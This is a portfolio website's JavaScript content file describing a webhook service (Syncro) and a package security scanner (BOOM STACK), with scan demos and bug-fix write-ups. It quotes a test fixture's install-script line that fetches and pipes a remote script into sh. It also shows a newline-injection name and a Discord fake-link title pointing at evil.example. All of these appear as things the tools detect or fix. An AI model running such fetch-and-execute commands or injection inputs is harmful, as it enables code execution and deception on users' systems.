/* Everything on the site that changes without touching the design. */

// Trailers. To swap a film, replace the files in video/ or change the names here. Nothing loads until somebody presses play.
// "note" is the line under the window. Leave a project out and its window says "Trailer soon".
const TRAILERS = {
  syncro: { video: 'video/syncro.mp4', poster: 'video/syncro.jpg', alt: 'A frame from the Syncro trailer: a push passes under a gate, with the words Signed, or stopped.', length: '36 seconds', peek: 'video/syncro-peek.mp4' },
  boomstack: { video: 'video/boomstack.mp4', poster: 'video/boomstack.jpg', alt: 'A frame from the BOOM STACK trailer: the logo, and the words Stop it before it runs.', length: '98 seconds', note: 'The trailer shows the whole idea, with an early version in the terminal. Today npm packages get the full check and PyPI files a lighter one. Shadow AI is still in development.', peek: 'video/boomstack-peek.mp4' },
};

// Three real scans. "report" is copied from docs/demo.md in the BoomStack repository, with lines left out where it says "...".
const SCANS = [
  { name: 'express@5.2.1', score: .1, says: "The real package. It loads a network module, and it's a web framework, so it should.", report: `$ boomstack scan express@5.2.1
Integrity: sha512 verified against registry.npmjs.org
Advisory:  OSV: no advisories for express@5.2.1
Verdict:   <b>ALLOW</b>   rule default, policy default-0.2 (builtin)
Risk:      0.10 of 1, band low   (warn at 0.40, block at 0.75; placeholder thresholds)
...
Findings: 3 (1 counted in the score)
  LOW      net.outbound  package/lib/application.js:19
           The code loads a network module.
           > var http = require('node:http');` },
  { name: 'expresz@1.0.0', score: .49, says: 'We made this one. The code is harmless, but the name is one letter away from express. Nobody was there to confirm the warning, so the run ends as a block.', report: `$ boomstack scan demo/fixtures/expresz-1.0.0.tgz
Integrity: computed (sha512) from the local file, not checked against a registry
Advisory:  local file: not looked up, because its name is only its own claim
Verdict:   <b>WARN</b> -> BLOCK (not confirmed: scan does not install)   rule warn-high, policy default-0.2 (builtin)
Risk:      0.49 of 1, band high   (warn at 0.40, block at 0.75; placeholder thresholds)
...
Findings: 1 (1 counted in the score)
  HIGH     name.edit_distance  name
           The name is one edit away from the popular package 'express'.
           > expresz vs express (distance 1)` },
  { name: 'install-remote@1.0.0', score: 1, says: 'We made this one too, to look as bad as it gets. Its install script downloads code and runs it straight away.', report: `$ boomstack scan demo/fixtures/bs-fixture-install-remote-1.0.0.tgz
Verdict:   <u>BLOCK</u>   rule block-critical, policy default-0.2 (builtin)
Risk:      1.00 of 1, band critical   (warn at 0.40, block at 0.75; placeholder thresholds)
...
  CRITICAL hooks.remote_exec  package/package.json:6  [runs at install]
           An install script downloads code and runs it straight away.
           > curl -s http://192.0.2.1/x.sh | sh
...
Exit code 4: blocked by policy` },
];

// Architecture diagrams, drawn by diagram.js. "at" is the place on the grid (row / column), "phone" the same on a small screen.
// "own" means it is code from the project, so the name is heavy. A wire is "from>to", then the sides it joins on a wide screen and on a phone.
const DIAGRAMS = {
  syncro: {
    nodes: {
      gh: { name: 'GitHub', says: 'Somebody pushes or opens a pull request.', at: '1/1', phone: '1/1' },
      gw: { name: 'API Gateway', says: 'The front door. Two requests a second, with room for short bursts.', at: '1/2', phone: '2/1' },
      fn: { own: 1, name: 'Webhook handler', says: 'A Lambda. It checks the signature, claims the delivery, gets the line counts from GitHub and posts the message.', at: '1/3/2/5', phone: '3/1' },
      dc: { name: 'Discord', says: "That team's channel, and nobody else's.", at: '1/5', phone: '4/1' },
      rj: { own: 1, name: 'Recovery job', says: 'Every ten minutes, asks GitHub to resend what failed.', at: '2/1', phone: '1/2' },
      os: { own: 1, name: 'Off switch', says: 'Shuts the door when a flood goes on for three hours.', at: '2/2', phone: '2/2' },
      sm: { name: 'Parameter Store', says: 'The keys and Discord addresses, encrypted.', at: '2/3', phone: '3/2' },
      dd: { name: 'DynamoDB', says: 'One table for claims, teams and history.', at: '2/4', phone: '4/2' },
      db: { own: 1, name: 'Dashboard', says: 'React, behind a sign-in. Where a team picks its repos and channel.', at: '2/5', phone: '5/2' },
    },
    wires: ['gh>gw rl bt', 'gw>fn rl bt', 'fn>dc rl bt', 'fn>sm bt rl', 'fn>dd bt rl', 'rj>gh tb lr', 'os>gw tb lr', 'db>dd lr tb'],
    cases: [
      { name: 'A normal push', rest: 1, on: 'gh>gw gw>fn fn>sm fn>dd fn>dc', says: "GitHub sends a signed webhook. The handler checks it, claims it, asks GitHub for the line counts and posts to that team's channel." },
      { name: 'A fake webhook', on: 'gw>fn fn>sm', stop: 'fn', says: "Anyone who finds the address can send to it. Without the right signature they get a 401 before the message is even parsed. Nothing is saved and nothing is posted." },
      { name: 'Sent twice', on: 'gh>gw gw>fn fn>sm fn>dd', stop: 'dd', says: 'Both copies try to write the same claim, and DynamoDB lets one of them through. The other is told it has been handled, and stops there.' },
      { name: 'Crashes halfway', on: 'gh>gw gw>fn! rj>gh', bad: 'fn', says: "The claim runs out after 60 seconds, so a dead run can't hold on to it. GitHub lists the webhook as failed, the recovery job asks for it again, and the next run picks it up." },
      { name: 'Discord is down', on: 'gh>gw gw>fn fn>sm fn>dd fn>dc! rj>gh', bad: 'dc', says: "Short hiccups are retried on the spot. If that doesn't help, the handler answers with an error, so GitHub lists the webhook as failed and the recovery job gets it sent again. Five times at most, over about 21 hours." },
      { name: "The keys can't be read", on: 'gh>gw gw>fn fn>sm! rj>gh', bad: 'sm', says: "Without the secret there's no way to check a signature, so everything is turned away until it's back. The recovery job then gets those webhooks sent again." },
      { name: 'Somebody floods it', on: 'os>gw', stop: 'gw', says: 'Past two requests a second, API Gateway answers 429 and the handler never runs. After three busy hours in a row, an alarm runs the off switch and the API closes. I open it again by hand, and what failed in the last day gets sent.' },
    ],
  },
  cloud: {
    nodes: {
      go: { name: 'A push', says: 'You push code and ask for a build.', at: '1/1', phone: '1/1/2/3' },
      ap: { name: 'API server', says: "Checks who's asking and keeps track of every build.", at: '1/2', phone: '2/1/3/3' },
      qu: { name: 'Queue', says: 'A rush of builds waits in line here, so the server stays up.', at: '1/3', phone: '3/1/4/3' },
      wk: { name: 'Workers', says: 'Each build gets its own Docker container, with hard limits on CPU, memory and time.', at: '1/4', phone: '4/1/5/3' },
      lo: { name: 'Live logs', says: 'In your browser, line by line, while the build runs.', at: '1/5', phone: '5/1/6/3' },
    },
    wires: ['go>ap rl bt', 'ap>qu rl bt', 'qu>wk rl bt', 'wk>lo rl bt'],
    cases: [{ rest: 1, on: 'go>ap ap>qu qu>wk wk>lo' }],
  },
  boomstack: {
    nodes: {
      r1: { name: 'npm registry', says: 'Which versions exist.', at: '1/1', phone: '1/2' },
      ov: { name: 'OSV', says: 'A public list of known malware.', at: '1/2', phone: '2/2' },
      r2: { name: 'npm registry', says: 'The package file.', at: '1/3', phone: '3/2' },
      rs: { own: 1, name: 'Resolve', says: 'Turns the name you typed into one exact version.', at: '2/1', phone: '1/1' },
      lu: { own: 1, name: 'Look up', says: 'Is that version already known to be malicious?', at: '2/2', phone: '2/1' },
      dl: { own: 1, name: 'Download', says: 'Into memory, with a limit on size.', at: '2/3', phone: '3/1' },
      vf: { own: 1, name: 'Verify', says: "The bytes have to match the registry's hash.", at: '2/4', phone: '4/1/5/3' },
      rd: { own: 1, name: 'Read', says: 'JavaScript becomes a syntax tree. None of it runs.', at: '2/5', phone: '5/1/6/3' },
      ju: { own: 1, name: 'Judge', says: 'Four checks: install scripts, code, name and history.', at: '3/1', phone: '6/1/7/3' },
      sc: { own: 1, name: 'Score', says: 'One number, from 0 to 1.', at: '3/2', phone: '7/1/8/3' },
      de: { own: 1, name: 'Decide', says: 'Allow, then Warn from 0.40, then Block from 0.75.', at: '3/3', phone: '8/1/9/3' },
      go: { own: 1, name: 'Install', says: 'Only if you asked for it, with install scripts off.', at: '3/4', phone: '9/1' },
      lg: { own: 1, name: 'Log', says: 'One line for every run, whatever the answer was.', at: '3/5', phone: '10/1' },
      np: { name: 'npm', says: 'Does the installing.', at: '4/4', phone: '9/2' },
      ev: { name: 'events.log', says: 'A file on your own machine.', at: '4/5', phone: '10/2' },
    },
    wires: ['r1>rs bt lr', 'ov>lu bt lr', 'r2>dl bt lr', 'rs>lu rl bt', 'lu>dl rl bt', 'dl>vf rl bt', 'vf>rd rl bt', 'rd>ju bt bt', 'ju>sc rl bt', 'sc>de rl bt', 'de>go rl bt', 'go>lg rl bt', 'go>np bt rl', 'lg>ev bt rl', 'rs>de bt ll skip', 'lu>de bt ll skip', 'vf>de bt ll skip', 'de>lg tt ll skip'],
    cases: [
      { name: 'A clean package', rest: 1, on: 'r1>rs rs>lu ov>lu lu>dl r2>dl dl>vf vf>rd rd>ju ju>sc sc>de de>go go>np go>lg lg>ev', says: 'Every step passes and the score stays under 0.40, so the answer is Allow. npm only runs if you asked for the install, and install scripts stay switched off.' },
      { name: 'Known malware', on: 'r1>rs rs>lu ov>lu lu>de de>lg lg>ev', stop: 'lu', says: "OSV already lists that exact version as malicious. It's blocked right there and never downloaded." },
      { name: "OSV doesn't answer", on: 'r1>rs rs>lu ov>lu! lu>dl r2>dl dl>vf vf>rd rd>ju ju>sc sc>de de>lg lg>ev', bad: 'ov', says: "A saved answer from the last seven days will do. Without one the scan carries on, but it counts as incomplete, and an incomplete scan never gets a clean Allow. You get a warning. In CI it's blocked." },
      { name: 'A swapped file', on: 'r1>rs rs>lu ov>lu lu>dl r2>dl dl>vf vf>de de>lg lg>ev', stop: 'vf', says: "The bytes don't match the hash the registry published. The file is never opened, and the answer is Block." },
      { name: 'The registry is down', on: 'r1>rs! rs>de de>lg lg>ev', bad: 'r1', says: "Nothing could be checked, and the answer says so. You get a warning, or a block in CI. It never comes out as clean." },
      { name: 'It takes too long', on: 'r1>rs rs>lu ov>lu lu>dl r2>dl dl>vf vf>rd rd>ju ju>sc sc>de de>lg lg>ev', stop: 'rd', says: "After five minutes it stops collecting and judges what it has found so far. The scan counts as incomplete, so it can't pass as clean." },
      { name: 'npm gets another file', on: 'r1>rs rs>lu ov>lu lu>dl r2>dl dl>vf vf>rd rd>ju ju>sc sc>de de>go go>np! go>lg lg>ev', bad: 'np', says: "npm downloads the package again to install it. So afterwards the lockfile has to show the same version and hash that were scanned. If it doesn't, the install counts as failed." },
    ],
  },
};

// GitHub activity. The page asks for fresh numbers on every visit; this saved copy is the fallback.
const GITHUB = {
  user: 'BuggyPratiK', from: '2025-12-21', to: '2026-12-24', total: 357, savedOn: '24 December 2026',
  days: { '2026-01-11': 9, '2026-04-18': 2, '2026-04-19': 3, '2026-05-27': 8, '2026-09-07': 1, '2026-09-08': 3, '2026-10-03': 1, '2026-10-24': 1, '2026-10-25': 4, '2026-11-07': 1, '2026-11-08': 7, '2026-11-09': 1, '2026-11-10': 6, '2026-11-13': 18, '2026-11-14': 3, '2026-11-15': 39, '2026-11-16': 12, '2026-11-18': 33, '2026-11-19': 2, '2026-11-21': 8, '2026-11-22': 3, '2026-12-06': 2, '2026-12-07': 17, '2026-12-08': 23, '2026-12-09': 43, '2026-12-10': 26, '2026-12-23': 81 },
};

// icon : name : projects that use it (s = Syncro, b = BOOM STACK, c = planned for the cloud build system, p = this site). Ideas have no icon, so theirs is left empty
const SKILLS = {
  'System design': ':Event-driven architecture:s, :Serverless:s, :Multi-tenancy:s, :Infrastructure as code:s, :Plugin architecture:b, :Fail-safe defaults:sb',
  'Distributed systems': ':Idempotency:s, :Conditional writes:s, :Retries with backoff:s, :Rate limiting:s, :Fair scheduling:s, :Failure recovery:s, :Shared deadlines:sb',
  'Data modelling': ':Single-table design:s, :Transactions:s, :Strong consistency:s, :Cursor pagination:s, :Caching:b',
  'Security': ':Webhook signatures:s, :Role-based access:s, :Encrypted secrets:s, :Integrity checks:b, :Static analysis:b, :Input validation:sb',
  'Languages': 'typescript:TypeScript:sc, javascript:JavaScript, python:Python:b, gnubash:Bash, cplusplus:C++, openjdk:Java',
  'Backend': 'nodedotjs:Node.js:sc, express:Express, socketdotio:WebSockets:c, jsonwebtokens:JWT:s',
  'Databases': 'amazondynamodb:DynamoDB:s, postgresql:PostgreSQL:c, mongodb:MongoDB, redis:Redis:c, cloudflare:Cloudflare D1:p',
  'Cloud and DevOps': 'amazonwebservices:AWS:s, awslambda:Lambda:s, amazonapigateway:API Gateway:s, cloudflareworkers:Cloudflare Workers:p, docker:Docker:sc, githubactions:GitHub Actions:s, linux:Linux',
  'Frontend': 'react:React:s, nextdotjs:Next.js:c, tailwindcss:Tailwind CSS:s, html5:HTML:s, css3:CSS:s',
  'Tools': 'git:Git:sbc, jest:Jest:s, pytest:pytest:b, postman:Postman, prisma:Prisma, neovim:Neovim, archlinux:Arch Linux',
};

// Proof of work. "g" is the character that stands for the bug.
const SY='https://github.com/BuggyPratiK/Syncro/commit/',BS='https://github.com/spongebob2005/BoomStack/commit/';
// "x" is a small picture of the bug that switches between before and after the fix: what to show, then a line for each
const POSTS=[
{id:'lost-reply',g:'?',t:'Syncro mistook its own claim for a duplicate',p:'Syncro',c:SY+'6a657db',b:`
<p>GitHub can deliver the same webhook twice. So before Syncro handles one, it claims the delivery's ID with a conditional write in DynamoDB. If the ID is already taken, the write fails and Syncro stops. That's how a team gets one message and not two.</p>
<p>But sometimes the write works and DynamoDB's reply never makes it back. The AWS SDK doesn't know it worked, so it quietly tries again. The second try finds a claim, reports a duplicate, and the event is dropped. The claim it found was its own.</p>
<p>Now every claim carries a random ID. When the condition fails, DynamoDB hands back the item that's already there, and Syncro checks whose ID is on it.</p>
<pre><i>// the write asks for the old item if its condition fails</i>
const claimId = randomUUID();
...
return oldItem(error.Item)?.claim_id === <b>claimId</b>;</pre>`},
{id:'line-break',g:'$',t:'A dollar sign let a line break through',p:'BOOM STACK',c:BS+'5f1a195',x:[`<code class="cmd">npm.cmd install left-pad<b class="brk" title="A line break">↵</b><span class="cut">@1.3.0 --ignore-scripts</span></code>`,
 'The name passes. cmd.exe stops at the line break, and the flag never reaches npm.', 'The name is refused, because it ends in a line break. npm never starts.'],b:`
<p>BOOM STACK installs packages with <code>--ignore-scripts</code>, so they can't run code on your machine while installing. That flag comes after the package name in the command.</p>
<p>I checked names with a regex that ended in <code>$</code>. In Python, <code>$</code> also matches just before a line break at the end of the text, so a name with one on the end passed the check. On Windows, cmd.exe treats a line break as the end of the command. Everything after the name was cut off, including the flag.</p>
<p><code>\\Z</code> only matches the very end. I swapped it in everywhere a pattern guards a name, a version, a host or an npm argument.</p>
<pre><u>- r"^[A-Za-z0-9@/._~:=+-]+$"</u>
<b>+ r"^[A-Za-z0-9@/._~:=+-]+\\Z"</b></pre>`},
{id:'fake-link',g:'[',t:'A pull request title could post a fake link',p:'Syncro',c:SY+'55e1eda',x:[`<div class="msg"><span>A stranger opened a pull request</span><b><i class="shown">Read the docs</i><i class="typed">[Read the docs](https://evil.example)</i></b></div>`,
 "The team sees a normal link. Nothing shows where it goes.", 'The team sees what was really typed.'],b:`
<p>Anyone can open a pull request on a public repo, and Syncro posts its title in the team's Discord. Discord turns <code>[text](url)</code> into a link that shows the text and hides the address. So a stranger could write a title like that and have Syncro post it under its own name.</p>
<p>Everything written by a GitHub user now goes through one function that escapes Discord's formatting and removes invisible characters. Plain web addresses still work, because Discord shows those in full. Syncro's messages can't ping anyone either.</p>
<pre>function escapeFormatting(text: string): string {
  return text.replace(<b>/[\\\\\`*_~|[\\]&lt;&gt;]/g</b>, "\\\\$&amp;");
}</pre>`},
{id:'deep-nesting',g:'{',t:'One nested file could kill the scanner',p:'BOOM STACK',c:BS+'6671025',b:`
<p>A JavaScript file can be nested so deeply that the parser runs out of stack. The parser does that recursion in native code, so Python never gets an exception to catch. The whole process just ends.</p>
<p>For a security scanner that's about the worst result: no verdict, and nothing in the audit log.</p>
<p>Python only lets you pick a stack size for a new thread. So the parsing now runs in its own thread, with a stack sized for the biggest file the scanner accepts.</p>
<pre>stack_mb = min(limits.max_file_mb * <b>64</b>, 255)
threading.stack_size(stack_mb * 1024 * 1024)
worker = threading.Thread(target=work, daemon=True)</pre>`},
{id:'big-commit',g:'+',t:"A commit too big to save never got announced",p:'Syncro',c:SY+'bbb43f0',b:`
<p>Syncro used to save a push's commits in DynamoDB first and send the Discord message second. DynamoDB refuses anything over 400 KB, and a commit that touches thousands of files can go past that. The save failed, so the message never went out. Every retry began with the same save and failed the same way.</p>
<p>The team cares about the message. The saved copy is a bonus. So the message goes first now, long commits are trimmed before saving, and if a save still fails it gets logged and nothing else stops.</p>
<pre>const MAX_STORED_MESSAGE_CHARS = <b>10_000</b>;
const MAX_STORED_FILES = <b>300</b>;</pre>`},
{id:'taking-turns',g:'…',t:'One busy team could hold up everyone else',p:'Syncro',c:SY+'d95a2d2',x:[`<div class="turns">${Array.from({ length: 13 }, (_, i) => `<i style="--a:${i};--b:${i === 12 ? 1 : i ? i + 1 : 0}"></i>`).join('')}<span>This run</span><span>Later</span></div>`,
 'A busy team has twelve waiting, so the green one, from another team, has to wait for a later run.', 'One from each team first, so the green one goes out in this run.', 'Drawn with room for eight. The real job has room for 50.'],b:`
<p>When messages fail, a job that runs every ten minutes gets them sent again. All teams share that job, and it can ask for 50 at most in one run. So one team with hundreds of failures could fill run after run, while another team's single message waited behind them.</p>
<p>Now teams take turns: one message from each, then a second from each, and so on. The team with one failed message gets it in the next run.</p>
<pre>const turn = counts.get(delivery.installation_id) ?? 0;
counts.set(delivery.installation_id, turn + 1);
...
.sort((a, b) => <b>a.turn - b.turn</b>)</pre>`}];
